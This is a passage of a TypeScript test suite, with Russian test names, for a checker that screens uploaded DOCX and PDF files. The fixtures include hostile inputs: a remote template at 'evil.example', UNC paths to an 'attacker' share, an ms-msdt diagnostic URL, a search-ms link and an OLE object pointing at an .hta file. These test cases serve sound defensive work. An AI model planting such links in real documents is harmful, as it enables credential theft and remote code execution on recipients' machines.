    // хранилище не отдало кусок — не документ, а не падение
    expect(
      await checkDocument(data.byteLength, async (s, e) => (s === 0 ? data.slice(s, e + 1) : null)),
    ).toEqual({ ok: false, error: 'not_document' });
  });

  it('пустой файл — не документ', async () => {
    expect(await checkDocument(0, reader(new Uint8Array()).read)).toEqual({
      ok: false,
      error: 'not_document',
    });
  });
});

describe('Word: что видят программы, которые читают архив иначе, чем мы', () => {
  const NS = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
  const rels = (...items: string[]) =>
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
    '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
    items.join('') +
    '</Relationships>';
  const rel = (type: string, target: string, mode = 'External') =>
    `<Relationship Id="r1" Type="${NS}/${type}" Target="${target}" TargetMode="${mode}"/>`;
  const template = rels(rel('attachedTemplate', 'https://evil.example/t.dotm'));
  const withRels = (
    name: string,
    xml: string | Uint8Array,
    more: Partial<Exclude<ZipItem, string>> = {},
  ) => zip([...DOCX, { name, data: xml, deflate: true, ...more }]);

  it.each([
    ['управляющий символ', 'word/_rels/settings.xml.rels\u0000'],
    ['%-код точки', 'word/_rels/settings.xml%2Erels'],
    ['%-код косой черты', 'word%2F_rels/settings.xml.rels'],
    ['%-код буквы', 'word/vbaProj%65ct.bin'],
    ['испорченный %-код', 'word/media/a%zz.png'],
    ['«/» в начале', '/word/vbaProject.bin'],
    ['отрезок «..»', 'word/../word/vbaProject.bin'],
    ['отрезок «.»', 'word/./styles2.xml'],
    ['пустой отрезок', 'word//styles2.xml'],
    ['точка в конце', 'word/vbaProject.bin.'],
  ])('имя записи: %s — не документ', async (_what, name) => {
    expect(await check(zip([...DOCX, name]))).toEqual({ ok: false, error: 'not_document' });
  });

  it('обычные имена: папка, %-код пробела и букв не латиницей', async () => {
    expect(
      await check(zip([...DOCX, 'word/', 'word/media/image%201.png', 'word/media/%D0%BA.png'])),
    ).toEqual({ ok: true, kind: 'document' });
  });

  it.each([
    ['контрольная сумма не сходится', { crc: 0x12345678 }],
    ['другое имя в заголовке записи', { localName: 'word/_rels/styles.xml.rels' }],
    ['другой способ сжатия в заголовке записи', { localMethod: 0 }],
    ['мусор за сжатыми данными', { padding: 200_000 }],
  ])('запись связей: %s — не документ', async (_what, more) => {
    expect(await check(withRels('word/_rels/settings.xml.rels', template, more))).toEqual({
      ok: false,
      error: 'not_document',
    });
  });

  it('размер 0 в оглавлении при настоящем содержимом — не документ, а не пустой файл', async () => {
    expect(await check(withRels('word/_rels/settings.xml.rels', template, { size: 0 }))).toEqual({
      ok: false,
      error: 'not_document',
    });
  });

  it('размеры и сумма после данных (бит 3), как у Java и LibreOffice, — читаются', async () => {
    expect(
      await check(withRels('word/_rels/settings.xml.rels', template, { descriptor: true })),
    ).toEqual({ ok: false, error: 'word_external' });
    expect(
      await check(zip(DOCX.map((name) => ({ name, deflate: true, descriptor: true })))),
    ).toEqual({ ok: true, kind: 'document' });
  });

  describe('кодировка служебных файлов', () => {
    const utf16 = (text: string, bom: boolean) => {
      const out = new Uint8Array((bom ? 2 : 0) + text.length * 2);
      if (bom) out.set([0xff, 0xfe]);
      for (let i = 0; i < text.length; i++)
        new DataView(out.buffer).setUint16((bom ? 2 : 0) + i * 2, text.charCodeAt(i), true);
      return out;
    };

    it.each([
      ['UTF-16 без метки, с переводом строки в начале', utf16(`\n${template}`, false)],
      ['UTF-7 в объявлении', template.replace('UTF-8', 'UTF-7')],
      ['windows-1251 в объявлении', template.replace('UTF-8', 'windows-1251')],
      ['неправильные байты UTF-8', concat(enc.encode(template), new Uint8Array([0xc3, 0x28]))],
    ])('%s — не документ', async (_what, xml) => {
      expect(await check(withRels('word/_rels/settings.xml.rels', xml))).toEqual({
        ok: false,
        error: 'not_document',
      });
    });

    it('UTF-16 с меткой и объявлением UTF-16 — разбирается', async () => {
      const xml = utf16(template.replace('UTF-8', 'UTF-16'), true);
      expect(await check(withRels('word/_rels/settings.xml.rels', xml))).toEqual({
        ok: false,
        error: 'word_external',
      });
    });
  });

  it.each([
    [
      'объект OLE по типу связи, хотя файл назван картинкой',
      rel('oleObject', 'media/x.png', 'Internal'),
      'word_objects',
    ],
    ['объект OLE с диска автора', rel('oleObject', 'C:\\Users\\Public\\x.hta'), 'word_objects'],
    ['элемент ActiveX', rel('control', 'activeX/x.xml', 'Internal'), 'word_macros'],
    [
      'проект VBA по типу связи',
      `<Relationship Id="r1" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="m.dat"/>`,
      'word_macros',
    ],
    [
      'ActiveX по типу связи',
      `<Relationship Id="r1" Type="http://schemas.microsoft.com/office/2006/relationships/activeXControlBinary" Target="x.dat"/>`,
      'word_macros',
    ],
    ['вложенный документ', rel('subDocument', 'part2.docx'), 'word_external'],
  ])('связь: %s', async (_what, item, error) => {
    expect(await check(withRels('word/_rels/document.xml.rels', rels(item)))).toEqual({
      ok: false,
      error,
    });
  });

  it.each([
    ['сайт', 'https://example.ru/книга?x=1&amp;y=2'],
    ['почта', 'mailto:uchitel@example.ru'],
    ['телефон', 'tel:+79990000000'],
    ['СМС', 'sms:+79990000000'],
    ['Telegram', 'tg://resolve?domain=uchitel'],
    ['WhatsApp', 'whatsapp://send?phone=79990000000'],
    ['Viber', 'viber://chat?number=%2B79990000000'],
    ['свой файл рядом с документом', '../Конспекты/урок2.docx'],
    ['свой файл на диске', 'file:///C:/Users/Автор/Документы/урок.pdf'],
  ])('гиперссылка: %s — можно', async (_what, target) => {
    expect(
      await check(withRels('word/_rels/document.xml.rels', rels(rel('hyperlink', target)))),
    ).toEqual({ ok: true, kind: 'document' });
  });

  it.each([
    ['сетевая папка', '\\\\attacker\\share\\a.png'],
    ['сетевая папка через file:', 'file://attacker/share/a.docx'],
    ['сетевая папка путём Windows NT', '\\??\\UNC\\attacker\\share\\a.docx'],
    ['сетевая папка путём NT в адресе file:', 'file:///??/UNC/attacker/share/a.docx'],
    ['адрес, который запускает средство диагностики', 'ms-msdt:/id PCWDiagnostic'],
    ['поиск Windows по сетевой папке', 'search-ms:query=x&amp;crumb=location:\\\\attacker'],
  ])('гиперссылка: %s — нельзя', async (_what, target) => {
    expect(
      await check(withRels('word/_rels/document.xml.rels', rels(rel('hyperlink', target)))),
    ).toEqual({ ok: false, error: 'word_link' });
  });

  it('слово из типа с макросами в комментарии — не макросы', async () => {
    const xml = CONTENT_TYPES.replace('<Types', '<!-- без vbaProject и activeX --><Types');
    expect(
      await check(zip([{ name: '[Content_Types].xml', data: xml }, ...DOCX.slice(1)])),
    ).toEqual({ ok: true, kind: 'document' });
    const empty = CONTENT_TYPES.replace('<Types', '<!----><Types');
    expect(
      await check(zip([{ name: '[Content_Types].xml', data: empty }, ...DOCX.slice(1)])),
    ).toEqual({ ok: true, kind: 'document' });
  });

  it.each([
    [
      '«--» внутри комментария',
      template.replace('<Relationships', '<!-- a -- b --><Relationships'),
    ],
    [
      'комментарий кончается на «--->»',
      template.replace('<Relationships', '<!-- a ---><Relationships'),
    ],
    [
      'инструкция обработки после объявления',
      template.replace('<Relationships', '<?xml-stylesheet href="x.xsl"?><Relationships'),
    ],
    [
      'инструкция обработки внутри корня',
      template.replace('</Relationships>', '<?x y?></Relationships>'),
    ],
    [
      'xml:base у связи',
      template.replace('<Relationship ', '<Relationship xml:base="\\\\attacker\\share\\" '),
    ],
    ['неизвестный атрибут у связи', template.replace('<Relationship ', '<Relationship Extra="1" ')],
    ['атрибут у корня', template.replace('<Relationships ', '<Relationships Version="2" ')],
    [
      'элемент «constructor» с атрибутом',
      template.replace('</Relationships>', '<constructor a="1"/></Relationships>'),
    ],
    [
      'элемент «__proto__» с атрибутом',
      template.replace('</Relationships>', '<__proto__ a="1"/></Relationships>'),
    ],
  ])('служебный XML: %s — не документ', async (_what, xml) => {
    expect(await check(withRels('word/_rels/settings.xml.rels', xml))).toEqual({
      ok: false,
      error: 'not_document',
    });
  });

  it('неизвестный атрибут в [Content_Types].xml — не документ', async () => {
    const xml = CONTENT_TYPES.replace(
      '<Default Extension="xml"',
      '<Default xml:base="x" Extension="xml"',
    );
    expect(
      await check(zip([{ name: '[Content_Types].xml', data: xml }, ...DOCX.slice(1)])),
    ).toEqual({ ok: false, error: 'not_document' });
  });

  it.each([
    ['имя в Юникоде (0x7075): у записи другое имя', 0x7075],
    ['ZIP64 (0x0001): другие размеры и смещение', 0x0001],
    ['шифрование AES (0x9901)', 0x9901],
    ['сертификаты шифрования (0x0017)', 0x0017],
  ])('поле «extra» в оглавлении: %s — не документ', async (_what, id) => {
    const entry = { name: 'word/media/image1.png', extra: extraField(id, 12) };
    expect(await check(zip([...DOCX, entry]))).toEqual({ ok: false, error: 'not_document' });
  });

  it('поле «extra», которое не сходится по длине, — не документ', async () => {
    const broken = extraField(0x5455, 5).subarray(0, 7);
    expect(await check(zip([...DOCX, { name: 'word/media/image1.png', extra: broken }]))).toEqual({
      ok: false,
      error: 'not_document',
    });
  });

  it('обычные поля «extra» (время, права, запас места от Word) — не мешают', async () => {
    const usual = concat(extraField(0x000a, 32), extraField(0x5455, 5), extraField(0x7875, 11));
    const local = concat(extraField(0xa220, 30), extraField(0x5455, 13));
    expect(
      await check(zip(DOCX.map((name) => ({ name, extra: usual, localExtra: local })))),
    ).toEqual({ ok: true, kind: 'document' });
  });

  it.each([
    ['имя в Юникоде', 0x7075, 'not_document'],
    ['ZIP64, как у Commons Compress, при тех же размерах', 0x0001, 'word_external'],
  ])('поле «extra» в заголовке записи связей: %s', async (_what, id, error) => {
    const more = { localExtra: extraField(id, 16) };
    expect(await check(withRels('word/_rels/settings.xml.rels', template, more))).toEqual({
      ok: false,
      error,
    });
  });

  it('запись папки с содержимым — не документ: её прочтут как файл', async () => {
    expect(await check(zip([...DOCX, { name: 'word/', data: 'x' }]))).toEqual({
      ok: false,
      error: 'not_document',
    });
  });

  it.each(['word/media/image1.png/[0].piece', 'word/media/image1.png/[1].last.piece'])(
    'часть, разрезанная на куски (%s), — не документ',
    async (name) => {
      expect(await check(zip([...DOCX, name]))).toEqual({ ok: false, error: 'not_document' });
    },
  );
});

describe('PDF, в конце которого ZIP: и такой, какой открывают нестрогие программы', () => {
  const pdf = enc.encode('%PDF-1.7\n1 0 obj\n<<>>\nendobj\n');

  it('архив дописан к PDF: смещения архива — от его начала', async () => {
    expect(await check(concat(pdf, zip(DOCX)))).toEqual({ ok: false, error: 'not_document' });
  });

  it('байт после архива', async () => {
    expect(await check(zip(DOCX, { prefix: pdf, trailing: 1 }))).toEqual({
      ok: false,
      error: 'not_document',
    });
  });

  it('случайные байты записи конца в PDF без оглавления — обычный PDF', async () => {
    const stray = concat(pdf, new Uint8Array([0x50, 0x4b, 0x05, 0x06]), new Uint8Array(40));
    expect(await check(concat(stray, enc.encode('\n%%EOF')))).toEqual({ ok: true, kind: 'pdf' });
  });
});

describe('чтение с ограничением', () => {
  it('отдаёт байты, а слишком большой поток обрывает', async () => {
    const stream = () => new Blob([new Uint8Array(10).fill(7)]).stream();
    expect([...(await readLimited(stream(), 10))!]).toEqual(Array(10).fill(7));
    expect(await readLimited(stream(), 9)).toBeNull();
  });
});
